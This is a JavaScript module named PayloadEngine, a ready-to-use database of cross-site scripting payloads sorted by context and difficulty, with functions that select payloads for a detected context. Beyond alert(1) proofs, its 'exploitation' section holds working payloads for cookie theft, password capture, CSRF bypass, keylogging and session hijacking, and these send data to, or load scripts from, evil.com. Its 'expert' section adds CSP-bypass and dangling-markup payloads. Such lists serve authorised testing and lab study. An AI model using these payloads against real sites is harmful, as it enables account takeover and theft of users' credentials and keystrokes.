/**
 * PayloadEngine - Comprehensive XSS Payload Database
 * 
 * Covers:
 * - Apprentice Level (Basic XSS)
 * - Practitioner Level (Advanced XSS)
 * - Expert Level (CSP Bypass, AngularJS Sandbox Escape)
 * - Meta Tasks (Filter Probing, Encoding Bypass)
 */

const PayloadEngine = {

  // ═══════════════════════════════════════════════════════════════════
  // APPRENTICE LEVEL PAYLOADS
  // ═══════════════════════════════════════════════════════════════════

  apprentice: {

    // Reflected XSS into HTML context with nothing encoded
    htmlContextBasic: [
      '<script>alert(1)</script>',
      '<script>alert(document.domain)</script>',
      '<script>alert(document.cookie)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<body onload=alert(1)>',
      '<iframe src="javascript:alert(1)">',
      '<input onfocus=alert(1) autofocus>',
      '<marquee onstart=alert(1)>',
      '<video src=x onerror=alert(1)>',
      '<audio src=x onerror=alert(1)>',
      '<details open ontoggle=alert(1)>',
      '<embed src="javascript:alert(1)">',
      '<object data="javascript:alert(1)">',
    ],

    // Stored XSS into HTML context with nothing encoded
    storedHtmlContext: [
      '<script>alert("stored")</script>',
      '<img src=x onerror=alert("stored")>',
      '<svg/onload=alert("stored")>',
      '<body onload=alert("stored")>',
      '"><script>alert("stored")</script>',
      "'-alert('stored')-'",
    ],

    // DOM XSS in document.write sink using location.search
    domDocumentWrite: [
      '"><script>alert(1)</script>',
      '\');alert(1);//',
      '</script><script>alert(1)</script>',
      '"-alert(1)-"',
      '<img src=x onerror=alert(1)>',
      '\\x3cscript\\x3ealert(1)\\x3c/script\\x3e',
    ],

    // DOM XSS in innerHTML sink using location.search
    domInnerHTML: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<iframe src="javascript:alert(1)">',
      '<body onload=alert(1)>',
      '<input onfocus=alert(1) autofocus>',
      '<details open ontoggle=alert(1)>',
      '<math><maction actiontype="statusline#" xlink:href="javascript:alert(1)">CLICK</maction></math>',
    ],

    // DOM XSS in jQuery anchor href attribute sink
    domJQueryHref: [
      'javascript:alert(1)',
      'javascript:alert(document.domain)',
      'javascript:alert(document.cookie)',
      "javascript:eval('alert(1)')",
      'data:text/html,<script>alert(1)</script>',
      'javascript://%0aalert(1)',
    ],

    // DOM XSS in jQuery selector sink using hashchange
    domJQuerySelector: [
      '<img src=x onerror=alert(1)>',
      '#<img src=x onerror=alert(1)>',
      '"><img src=x onerror=alert(1)>',
      '<svg/onload=alert(1)>',
    ],

    // Reflected XSS into attribute with angle brackets HTML-encoded
    attributeContext: [
      '" onmouseover="alert(1)',
      '" onfocus="alert(1)" autofocus="',
      '" onclick="alert(1)',
      "' onmouseover='alert(1)",
      "' onfocus='alert(1)' autofocus='",
      '" onmouseenter="alert(1)',
      '" onload="alert(1)',
      '" onerror="alert(1)',
      "' onclick='alert(1)'",
      '" accesskey="x" onclick="alert(1)" x="',
    ],

    // Stored XSS into anchor href with double quotes encoded
    anchorHrefContext: [
      'javascript:alert(1)',
      'javascript:alert(document.domain)',
      'javascript:fetch("https://evil.com/?c="+document.cookie)',
      "javascript:eval('alert(1)')",
      'javascript://%0aalert(1)//',
      'data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==',
    ],

    // Reflected XSS into JavaScript string with angle brackets encoded
    jsStringContext: [
      "'-alert(1)-'",
      '"-alert(1)-"',
      "';alert(1);//",
      '";alert(1);//',
      "\\';alert(1);//",
      '\\"};alert(1);//',
      '</script><script>alert(1)</script>',
      "'+alert(1)+'",
      '`-alert(1)-`',
      '${alert(1)}',
    ],
  },

  // ═══════════════════════════════════════════════════════════════════
  // PRACTITIONER LEVEL PAYLOADS (XSS Mastery)
  // ═══════════════════════════════════════════════════════════════════

  practitioner: {

    // DOM XSS in document.write inside <select> element
    domSelectElement: [
      '</option></select><img src=x onerror=alert(1)>',
      '</option></select><svg onload=alert(1)>',
      '</option><script>alert(1)</script>',
      '"></option></select><body onload=alert(1)>',
      '</option></select><input onfocus=alert(1) autofocus>',
    ],

    // DOM XSS in AngularJS expression with encoding
    angularJSExpression: [
      '{{$on.constructor("alert(1)")()}}',
      '{{constructor.constructor("alert(1)")()}}',
      '{{$eval.constructor("alert(1)")()}}',
      '{{"a]".constructor.prototype.charAt="".valueOf;$eval("x]alert(1)//")}}',
      '{{toString.constructor("alert(1)")()}}',
      "{{$new.constructor('alert(1)')()}}",
      '{{["a]"].constructor.prototype.join="".valueOf;$eval("x]alert(1)//")}}',
    ],

    // Reflected DOM XSS
    reflectedDomXSS: [
      '\\"-alert(1)}}//',
      '\\"-alert(1);//',
      '"-alert(1)-"',
      "'-alert(1)-'",
      '</script><script>alert(1)</script>',
      '\\x3cscript\\x3ealert(1)\\x3c/script\\x3e',
    ],

    // Stored DOM XSS
    storedDomXSS: [
      '"><img src=x onerror=alert(1)>',
      "'-alert(1)-'",
      '</script><script>alert(1)</script>',
      '<svg onload=alert(1)>',
    ],

    // Reflected XSS with most tags and attributes blocked
    tagAttributeBlocked: [
      '<body onresize=alert(1)>',
      '<body onpopstate=alert(1)>',
      '<svg><animatetransform onbegin=alert(1)>',
      '<math><maction actiontype="statusline#" xlink:href="javascript:alert(1)">CLICK</maction></math>',
      '<xss id=x onfocus=alert(1) tabindex=1>#x',
      '<input onfocus=alert(1) autofocus>',
      '<textarea onfocus=alert(1) autofocus>',
      '<keygen onfocus=alert(1) autofocus>',
      '<video><source onerror=alert(1)>',
      '<audio src onerror=alert(1)>',
    ],

    // Reflected XSS with all tags blocked except custom ones
    customTagXSS: [
      '<xss id=x onfocus=alert(1) tabindex=1>#x',
      '<custom onclick=alert(1)>click me</custom>',
      '<x onfocus=alert(1) tabindex=1 id=x>#x',
      '<custom-tag onmouseover=alert(1)>hover</custom-tag>',
      '<my-tag onfocus=alert(1) tabindex=1 autofocus>',
    ],

    // Reflected XSS with some SVG markup allowed
    svgXSS: [
      '<svg><animatetransform onbegin=alert(1)>',
      '<svg><animate onbegin=alert(1)>',
      '<svg><set onbegin=alert(1)>',
      '<svg><discard onbegin=alert(1)>',
      '<svg onload=alert(1)>',
      '<svg><a xlink:href="javascript:alert(1)"><text x="20" y="20">Click</text></a></svg>',
      '<svg><foreignObject><body onload=alert(1)></body></foreignObject></svg>',
      '<svg><script>alert(1)</script></svg>',
      '<svg><image xlink:href="javascript:alert(1)">',
      '<svg><rect x="0" y="0" width="100" height="100" fill="red" onload="alert(1)"/>',
    ],

    // Reflected XSS in canonical link tag
    canonicalLinkXSS: [
      "' accesskey='x' onclick='alert(1)' '",
      '" accesskey="x" onclick="alert(1)" "',
      "javascript:alert(1)//",
      "' onfocus='alert(1)' autofocus='",
    ],

    // Reflected XSS into JS string with single quote and backslash escaped
    jsStringSingleQuoteEscaped: [
      '</script><script>alert(1)</script>',
      "\\';alert(1);//",
      '\\\';alert(1);//',
      '%27;alert(1);//',
      "&#39;;alert(1);//",
    ],

    // JS string with angle brackets, double quotes encoded, single quotes escaped
    jsStringMixedEncoding: [
      '</script><script>alert(1)</script>',
      "\\'-alert(1)//",
      '\\\'-alert(1)//',
      '&apos;-alert(1)//',
    ],

    // Stored XSS into onclick event with heavy encoding
    onclickStoredXSS: [
      "'-alert(1)-'",
      "&apos;-alert(1)-&apos;",
      "\\'-alert(1)-\\'",
      "&#39;-alert(1)-&#39;",
      "\\x27-alert(1)-\\x27",
      "\\u0027-alert(1)-\\u0027",
    ],

    // Reflected XSS into template literal with Unicode escaping
    templateLiteralXSS: [
      '${alert(1)}',
      '`+alert(1)+`',
      '\\x60;alert(1);//',
      '${alert(document.domain)}',
      '${constructor.constructor("alert(1)")()}',
      '`${alert(1)}`',
    ],
  },

  // ═══════════════════════════════════════════════════════════════════
  // PRACTITIONER LEVEL - EXPLOITATION PAYLOADS
  // ═══════════════════════════════════════════════════════════════════

  exploitation: {

    // Exploiting XSS to steal cookies
    cookieTheft: [
      '<script>fetch("https://evil.com/?c="+document.cookie)</script>',
      '<script>new Image().src="https://evil.com/?c="+document.cookie</script>',
      '<script>document.location="https://evil.com/?c="+document.cookie</script>',
      '<img src=x onerror=fetch("https://evil.com/?c="+document.cookie)>',
      '<svg onload=fetch("https://evil.com/?c="+document.cookie)>',
      '<script>navigator.sendBeacon("https://evil.com",document.cookie)</script>',
      '<script>var i=new Image();i.src="https://evil.com/?"+document.cookie;</script>',
    ],

    // Exploiting XSS to capture passwords
    passwordCapture: [
      '<input name=username id=username><input type=password name=password onchange="fetch(\'https://evil.com\',{method:\'POST\',body:username.value+\':\'+this.value})">',
      '<form action="https://evil.com"><input name=username><input type=password name=password><input type=submit></form>',
      '<script>document.forms[0].action="https://evil.com"</script>',
      '<script>var f=document.createElement("form");f.action="https://evil.com";f.innerHTML=\'<input name=pw>\';document.body.appendChild(f)</script>',
    ],

    // Exploiting XSS to bypass CSRF defenses
    csrfBypass: [
      '<script>fetch("/profile",{method:"POST",body:"email=attacker@evil.com",credentials:"include"})</script>',
      '<script>var xhr=new XMLHttpRequest();xhr.open("POST","/api/change-email");xhr.setRequestHeader("Content-Type","application/x-www-form-urlencoded");xhr.withCredentials=true;xhr.send("email=attacker@evil.com")</script>',
      '<script>fetch("/api/user",{credentials:"include"}).then(r=>r.text()).then(d=>fetch("https://evil.com",{method:"POST",body:d}))</script>',
      '<iframe src="/profile" onload="this.contentDocument.forms[0].email.value=\'evil@attacker.com\';this.contentDocument.forms[0].submit()">',
    ],

    // Keylogger payloads
    keylogger: [
      '<script>document.onkeypress=function(e){fetch("https://evil.com/?k="+e.key)}</script>',
      '<script>document.addEventListener("keydown",function(e){new Image().src="https://evil.com/?k="+e.key})</script>',
      '<script>var keys="";document.onkeypress=function(e){keys+=e.key;if(keys.length>10){fetch("https://evil.com/?k="+keys);keys=""}}</script>',
    ],

    // Session hijacking
    sessionHijack: [
      '<script>fetch("https://evil.com/steal?cookie="+document.cookie+"&url="+location.href)</script>',
      '<script>var s=document.createElement("script");s.src="https://evil.com/hook.js";document.body.appendChild(s)</script>',
      '<script>navigator.sendBeacon("https://evil.com",JSON.stringify({cookie:document.cookie,localStorage:localStorage,sessionStorage:sessionStorage}))</script>',
    ],
  },

  // ═══════════════════════════════════════════════════════════════════
  // EXPERT LEVEL PAYLOADS
  // ═══════════════════════════════════════════════════════════════════

  expert: {

    // AngularJS sandbox escape without strings
    angularSandboxNoStrings: [
      "{{$eval.constructor(atob('YWxlcnQoMSk='))()}}",
      '{{$on.constructor(this.alert(1))}}',
      "{{constructor.constructor('alert(1)')()}}",
      '{{"a]".constructor.prototype.charAt=[].join;$eval("x]alert(1)//")}}',
      '{{[].pop.constructor&#40"alert(1)"&#41&#40&#41}}',
      '{{$new.constructor(String.fromCharCode(97,108,101,114,116,40,49,41))()}}',
    ],

    // AngularJS sandbox escape with CSP
    angularSandboxCSP: [
      "<input id=x ng-focus=$event.composedPath()|orderBy:'(z]alert(z))(1)'>",
      "<input id=x ng-focus=$event.path|orderBy:'[].constructor.from([1],alert)'>",
      '{{$on.constructor("return this")().alert(1)}}',
      '<input autofocus ng-focus="$event.composedPath()|orderBy:\'(x]alert(x))(1)\'">',
    ],

    // XSS with event handlers and href blocked
    eventHandlerBlocked: [
      '<svg><animate xlink:href=#x attributeName=href values=javascript:alert(1) /></svg>',
      '<svg><animate xlink:href=#x attributeName=href from=javascript:alert(1) to=1 /></svg>',
      '<svg><set xlink:href=#x attributeName=href to=javascript:alert(1) /></svg>',
      '<svg><a id=x><rect width=100 height=100 /></a><animate xlink:href=#x attributeName=href to=javascript:alert(1) /></svg>',
    ],

    // XSS in JavaScript URL with characters blocked
    jsURLBlocked: [
      'javascript:x]alert(1)//',
      'javascript://%0aalert(1)',
      'javascript:/**/alert(1)',
      'javascript:alert`1`',
      'javascript:alert&lpar;1&rpar;',
      'javascript:eval(atob("YWxlcnQoMSk="))',
      'javascript:eval(String.fromCharCode(97,108,101,114,116,40,49,41))',
      'java\nscript:alert(1)',
      'java\tscript:alert(1)',
      'java\rscript:alert(1)',
    ],

    // XSS with strict CSP - dangling markup attack
    cspDanglingMarkup: [
      '"><img src="https://evil.com/collect?html=',
      '"><base href="https://evil.com/">',
      '"><form action="https://evil.com/collect"><input name=html>',
      "'><!--",
      '"><meta http-equiv="refresh" content="0;url=https://evil.com/">',
    ],

    // CSP bypass payloads
    cspBypass: [
      '<script src="https://cdnjs.cloudflare.com/ajax/libs/angular.js/1.6.0/angular.min.js"></script><div ng-app ng-csp>{{$eval.constructor("alert(1)")()}}</div>',
      '<script src="https://www.google.com/jsapi"></script><script>google.load("visualization","1",{"callback":alert})</script>',
      '<script src="https://accounts.google.com/o/oauth2/postmessageRelay"></script>',
      "<base href='https://evil.com/'><script src='/xss.js'></script>",
      '<object data="data:text/html,<script>alert(1)</script>">',
      '<embed src="data:text/html,<script>alert(1)</script>">',
      "<script src='https://unpkg.com/react@16/umd/react.production.min.js'></script>",
    ],

    // Mutation XSS (mXSS)
    mutationXSS: [
      '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
      '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
      '<form><math><mtext></form><form><mglyph><style><img src=x onerror=alert(1)>',
      '<svg><![CDATA[><img src=x onerror=alert(1)>]]>',
      '<math><mtext><table><mglyph><style><!--</style><img src=x onerror=alert(1)>',
    ],

    // Prototype pollution to XSS
    prototypePollution: [
      '__proto__[innerHTML]=<img src=x onerror=alert(1)>',
      'constructor[prototype][innerHTML]=<img src=x onerror=alert(1)>',
      '__proto__[srcdoc]=<script>alert(1)</script>',
      '__proto__[onload]=alert(1)',
    ],
  },

  // ═══════════════════════════════════════════════════════════════════
  // META TASKS - FILTER PROBING & DISCOVERY
  // ═══════════════════════════════════════════════════════════════════

  meta: {

    // Tag discovery probes
    tagProbes: [
      '<a>', '<abbr>', '<acronym>', '<address>', '<animate>', '<animatemotion>',
      '<animatetransform>', '<audio>', '<b>', '<base>', '<bdi>', '<bdo>', '<big>',
      '<blink>', '<blockquote>', '<body>', '<br>', '<button>', '<canvas>', '<caption>',
      '<center>', '<cite>', '<code>', '<col>', '<colgroup>', '<command>', '<content>',
      '<custom>', '<data>', '<datalist>', '<dd>', '<del>', '<details>', '<dfn>',
      '<dialog>', '<dir>', '<div>', '<dl>', '<dt>', '<element>', '<em>', '<embed>',
      '<fieldset>', '<figcaption>', '<figure>', '<font>', '<footer>', '<form>',
      '<frame>', '<frameset>', '<h1>', '<head>', '<header>', '<hgroup>', '<hr>',
      '<html>', '<i>', '<iframe>', '<image>', '<img>', '<input>', '<ins>', '<isindex>',
      '<kbd>', '<keygen>', '<label>', '<legend>', '<li>', '<link>', '<listing>',
      '<main>', '<map>', '<mark>', '<marquee>', '<math>', '<menu>', '<menuitem>',
      '<meta>', '<meter>', '<multicol>', '<nav>', '<nextid>', '<nobr>', '<noembed>',
      '<noframes>', '<noscript>', '<object>', '<ol>', '<optgroup>', '<option>',
      '<output>', '<p>', '<param>', '<picture>', '<plaintext>', '<pre>', '<progress>',
      '<q>', '<rb>', '<rp>', '<rt>', '<rtc>', '<ruby>', '<s>', '<samp>', '<script>',
      '<section>', '<select>', '<set>', '<shadow>', '<slot>', '<small>', '<source>',
      '<spacer>', '<span>', '<strike>', '<strong>', '<style>', '<sub>', '<summary>',
      '<sup>', '<svg>', '<table>', '<tbody>', '<td>', '<template>', '<textarea>',
      '<tfoot>', '<th>', '<thead>', '<time>', '<title>', '<tr>', '<track>', '<tt>',
      '<u>', '<ul>', '<var>', '<video>', '<wbr>', '<xmp>', '<xss>',
    ],

    // Event handler discovery probes
    eventProbes: [
      'onabort', 'onactivate', 'onafterprint', 'onafterscriptexecute', 'onafterupdate',
      'onanimationcancel', 'onanimationend', 'onanimationiteration', 'onanimationstart',
      'onauxclick', 'onbeforeactivate', 'onbeforecopy', 'onbeforecut', 'onbeforedeactivate',
      'onbeforeeditfocus', 'onbeforepaste', 'onbeforeprint', 'onbeforescriptexecute',
      'onbeforeunload', 'onbeforeupdate', 'onbegin', 'onblur', 'onbounce', 'oncancel',
      'oncanplay', 'oncanplaythrough', 'oncellchange', 'onchange', 'onclick', 'onclose',
      'oncontextmenu', 'oncontrolselect', 'oncopy', 'oncuechange', 'oncut', 'ondataavailable',
      'ondatasetchanged', 'ondatasetcomplete', 'ondblclick', 'ondeactivate', 'ondrag',
      'ondragdrop', 'ondragend', 'ondragenter', 'ondragleave', 'ondragover', 'ondragstart',
      'ondrop', 'ondurationchange', 'onemptied', 'onend', 'onended', 'onerror',
      'onerrorupdate', 'onexit', 'onfilterchange', 'onfinish', 'onfocus', 'onfocusin',
      'onfocusout', 'onformchange', 'onforminput', 'onfullscreenchange', 'onfullscreenerror',
      'ongotpointercapture', 'onhashchange', 'onhelp', 'oninput', 'oninvalid', 'onkeydown',
      'onkeypress', 'onkeyup', 'onlanguagechange', 'onlayoutcomplete', 'onload',
      'onloadeddata', 'onloadedmetadata', 'onloadend', 'onloadstart', 'onlosecapture',
      'onlostpointercapture', 'onmediacomplete', 'onmediaerror', 'onmessage', 'onmousedown',
      'onmouseenter', 'onmouseleave', 'onmousemove', 'onmouseout', 'onmouseover',
      'onmouseup', 'onmousewheel', 'onmove', 'onmoveend', 'onmovestart', 'onmozfullscreenchange',
      'onmozfullscreenerror', 'onmozpointerlockchange', 'onmozpointerlockerror', 'onmscontentzoom',
      'onmsfullscreenchange', 'onmsfullscreenerror', 'onmsgesturechange', 'onmsgesturedoubletap',
      'onmsgestureend', 'onmsgesturehold', 'onmsgesturestart', 'onmsgesturetap',
      'onmsgotpointercapture', 'onmsinertiastart', 'onmslostpointercapture', 'onmsmanipulationstatechanged',
      'onmspointercancel', 'onmspointerdown', 'onmspointerenter', 'onmspointerleave',
      'onmspointermove', 'onmspointerout', 'onmspointerover', 'onmspointerup', 'onoffline',
      'ononline', 'onoutofsync', 'onpage', 'onpagehide', 'onpageshow', 'onpaste', 'onpause',
      'onplay', 'onplaying', 'onpointercancel', 'onpointerdown', 'onpointerenter',
      'onpointerleave', 'onpointerlockchange', 'onpointerlockerror', 'onpointermove',
      'onpointerout', 'onpointerover', 'onpointerup', 'onpopstate', 'onprogress',
      'onpropertychange', 'onratechange', 'onreadystatechange', 'onreceived', 'onrepeat',
      'onreset', 'onresize', 'onresizeend', 'onresizestart', 'onresume', 'onreverse',
      'onrowdelete', 'onrowenter', 'onrowexit', 'onrowinserted', 'onrowsdelete',
      'onrowsinserted', 'onscroll', 'onsearch', 'onseek', 'onseeked', 'onseeking',
      'onselect', 'onselectionchange', 'onselectstart', 'onshow', 'onstalled', 'onstart',
      'onstop', 'onstorage', 'onsubmit', 'onsuspend', 'onsyncrestored', 'ontimeerror',
      'ontimeupdate', 'ontoggle', 'ontouchcancel', 'ontouchend', 'ontouchmove',
      'ontouchstart', 'ontransitioncancel', 'ontransitionend', 'ontransitionrun',
      'ontransitionstart', 'onunhandledrejection', 'onunload', 'onurlflip', 'onvolumechange',
      'onwaiting', 'onwebkitanimationend', 'onwebkitanimationiteration', 'onwebkitanimationstart',
      'onwebkitfullscreenchange', 'onwebkitfullscreenerror', 'onwebkitmouseforcechanged',
      'onwebkitmouseforcedown', 'onwebkitmouseforceup', 'onwebkitmouseforcewillbegin',
      'onwebkittransitionend', 'onwebkitwillrevealbottom', 'onwebkitwillrevealleft',
      'onwebkitwillrevealright', 'onwebkitwillrevealtop', 'onwheel',
    ],

    // Encoding bypass probes
    encodingBypass: [
      // HTML entities
      '&lt;script&gt;alert(1)&lt;/script&gt;',
      '&#60;script&#62;alert(1)&#60;/script&#62;',
      '&#x3c;script&#x3e;alert(1)&#x3c;/script&#x3e;',
      
      // Unicode
      '\\u003cscript\\u003ealert(1)\\u003c/script\\u003e',
      '\\x3cscript\\x3ealert(1)\\x3c/script\\x3e',
      
      // URL encoding
      '%3Cscript%3Ealert(1)%3C/script%3E',
      '%253Cscript%253Ealert(1)%253C/script%253E', // Double encoding
      
      // Mixed encoding
      '&lt;script>alert(1)</script>',
      '<script>alert(1)&lt;/script>',
      
      // Case variations
      '<ScRiPt>alert(1)</ScRiPt>',
      '<SCRIPT>alert(1)</SCRIPT>',
      '<scr<script>ipt>alert(1)</scr</script>ipt>',
      
      // Null bytes
      '<scr%00ipt>alert(1)</scr%00ipt>',
      '<scr\x00ipt>alert(1)</scr\x00ipt>',
      
      // Newlines and tabs
      '<scr\nipt>alert(1)</scr\nipt>',
      '<scr\tipt>alert(1)</scr\tipt>',
      '<scr\ript>alert(1)</scr\ript>',
    ],

    // Context detection probes
    contextProbes: [
      '"\'><',           // Basic probe
      '"><img src=x>',   // HTML context
      "'-'",             // JS string context
      '${7*7}',          // Template literal
      '{{7*7}}',         // Angular/Template engine
      '#{7*7}',          // Ruby ERB
      '<%= 7*7 %>',      // EJS/ERB
      '${7*7}',          // Freemarker
      '*{7*7}',          // Thymeleaf
      '@(7*7)',          // Razor
    ],

    // Filter evasion techniques
    filterEvasion: [
      // Capitalization
      '<ScRiPt>alert(1)</ScRiPt>',
      '<IMG SRC=x ONERROR=alert(1)>',
      
      // Extra spaces
      '<img   src=x   onerror=alert(1)>',
      '<img\tsrc=x\tonerror=alert(1)>',
      '<img\nsrc=x\nonerror=alert(1)>',
      
      // No quotes
      '<img src=x onerror=alert(1)>',
      
      // Backticks
      '<img src=x onerror=alert`1`>',
      
      // No parentheses
      '<img src=x onerror=alert`1`>',
      '<svg onload=alert&lpar;1&rpar;>',
      
      // Character references
      '<img src=x onerror=&#97;&#108;&#101;&#114;&#116;(1)>',
      
      // Concatenation
      '<img src=x onerror="al"+"ert(1)">',
      '<img src=x onerror=eval("ale"+"rt(1)")>',
      
      // Comments inside tags
      '<img src=x onerror="/**/alert(1)">',
      '<scr/**/ipt>alert(1)</scr/**/ipt>',
      
      // Protocol tricks
      'javascript:alert(1)',
      'jAvAsCrIpT:alert(1)',
      'javascript&#58;alert(1)',
      'javascript&#x3a;alert(1)',
      '&#106;avascript:alert(1)',
      'java\0script:alert(1)',
    ],
  },

  // ═══════════════════════════════════════════════════════════════════
  // DOM SINK SPECIFIC PAYLOADS
  // ═══════════════════════════════════════════════════════════════════

  domSinks: {

    // document.write
    documentWrite: [
      '</title><script>alert(1)</script>',
      '</script><script>alert(1)</script>',
      '"><script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
    ],

    // innerHTML
    innerHTML: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '<iframe src="javascript:alert(1)">',
      '<math><mtext><table><mglyph><style><img src=x onerror=alert(1)>',
    ],

    // outerHTML
    outerHTML: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
    ],

    // insertAdjacentHTML
    insertAdjacentHTML: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
    ],

    // eval
    eval: [
      'alert(1)',
      "eval('alert(1)')",
      'Function("alert(1)")()',
    ],

    // setTimeout/setInterval with string
    setTimeoutString: [
      'alert(1)',
      "eval('alert(1)')",
    ],

    // location (href, assign, replace)
    location: [
      'javascript:alert(1)',
      'javascript:alert(document.domain)',
    ],

    // jQuery specific
    jQueryHtml: [
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
    ],

    jQueryAttr: [
      'javascript:alert(1)',
      '" onmouseover="alert(1)',
    ],

    jQuerySelector: [
      '<img src=x onerror=alert(1)>',
      '#<img src=x onerror=alert(1)>',
    ],
  },

  // ═══════════════════════════════════════════════════════════════════
  // CONTEXT-AWARE PAYLOAD SELECTION
  // ═══════════════════════════════════════════════════════════════════

  /**
   * Get payloads based on detected context
   */
  getPayloadsForContext(context, level = 'all') {
    let payloads = [];

    switch (context) {
      case 'html_body':
        payloads = [
          ...this.apprentice.htmlContextBasic,
          ...this.practitioner.tagAttributeBlocked,
          ...this.practitioner.svgXSS,
        ];
        break;

      case 'attribute':
        payloads = [
          ...this.apprentice.attributeContext,
          ...this.practitioner.canonicalLinkXSS,
        ];
        break;

      case 'script':
        payloads = [
          ...this.apprentice.jsStringContext,
          ...this.practitioner.jsStringSingleQuoteEscaped,
          ...this.practitioner.jsStringMixedEncoding,
          ...this.practitioner.templateLiteralXSS,
        ];
        break;

      case 'url_attribute':
        payloads = [
          ...this.apprentice.anchorHrefContext,
          ...this.expert.jsURLBlocked,
        ];
        break;

      case 'event_handler':
        payloads = [
          ...this.practitioner.onclickStoredXSS,
        ];
        break;

      case 'angular':
        payloads = [
          ...this.practitioner.angularJSExpression,
          ...this.expert.angularSandboxNoStrings,
          ...this.expert.angularSandboxCSP,
        ];
        break;

      case 'dom_write':
        payloads = [
          ...this.apprentice.domDocumentWrite,
          ...this.domSinks.documentWrite,
        ];
        break;

      case 'dom_innerhtml':
        payloads = [
          ...this.apprentice.domInnerHTML,
          ...this.domSinks.innerHTML,
        ];
        break;

      case 'dom_jquery':
        payloads = [
          ...this.apprentice.domJQueryHref,
          ...this.apprentice.domJQuerySelector,
          ...this.domSinks.jQuerySelector,
        ];
        break;

      default:
        // Return polyglot payloads that work in multiple contexts
        payloads = this.getPolyglotPayloads();
    }

    // Filter by level if specified
    if (level === 'apprentice') {
      return payloads.slice(0, 10);
    } else if (level === 'practitioner') {
      return payloads.slice(0, 25);
    }

    return payloads;
  },

  /**
   * Get polyglot payloads that work across contexts
   */
  getPolyglotPayloads() {
    return [
      "jaVasCript:/*-/*`/*\\`/*'/*\"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e",
      "'\"-->]]>*/</script></style></title></textarea></noscript></template></select><img src=x onerror=alert(1)>",
      "'\"><img src=x onerror=alert(1)>",
      "'-alert(1)-'",
      '"><script>alert(1)</script>',
      '<img src=x onerror=alert(1)>',
      '<svg onload=alert(1)>',
      '{{constructor.constructor("alert(1)")()}}',
      '${alert(1)}',
      "\\'-alert(1)//",
    ];
  },

  /**
   * Get all payloads for comprehensive testing
   */
  getAllPayloads() {
    const all = [];

    // Collect from all categories
    Object.values(this.apprentice).forEach(arr => all.push(...arr));
    Object.values(this.practitioner).forEach(arr => all.push(...arr));
    Object.values(this.expert).forEach(arr => all.push(...arr));
    Object.values(this.domSinks).forEach(arr => all.push(...arr));

    // Remove duplicates
    return [...new Set(all)];
  },

  /**
   * Generate marker-based payloads for detection
   */
  generateMarkerPayloads(marker) {
    return [
      `<script>alert("${marker}")</script>`,
      `<img src=x onerror=alert("${marker}")>`,
      `<svg onload=alert("${marker}")>`,
      `"><script>alert("${marker}")</script>`,
      `'-alert('${marker}')-'`,
      `{{constructor.constructor("alert('${marker}')")()}}`,
      `<body onload=alert("${marker}")>`,
      `" onmouseover="alert('${marker}')`,
      `javascript:alert('${marker}')`,
      `<input onfocus=alert("${marker}") autofocus>`,
    ];
  },

  /**
   * Get payloads count by category
   */
  getPayloadStats() {
    const stats = {
      apprentice: 0,
      practitioner: 0,
      exploitation: 0,
      expert: 0,
      meta: 0,
      domSinks: 0,
    };

    Object.values(this.apprentice).forEach(arr => stats.apprentice += arr.length);
    Object.values(this.practitioner).forEach(arr => stats.practitioner += arr.length);
    Object.values(this.exploitation).forEach(arr => stats.exploitation += arr.length);
    Object.values(this.expert).forEach(arr => stats.expert += arr.length);
    Object.values(this.meta).forEach(arr => stats.meta += arr.length);
    Object.values(this.domSinks).forEach(arr => stats.domSinks += arr.length);

    stats.total = Object.values(stats).reduce((a, b) => a + b, 0);

    return stats;
  },
};

// Export
if (typeof module !== 'undefined') {
  module.exports = PayloadEngine;
}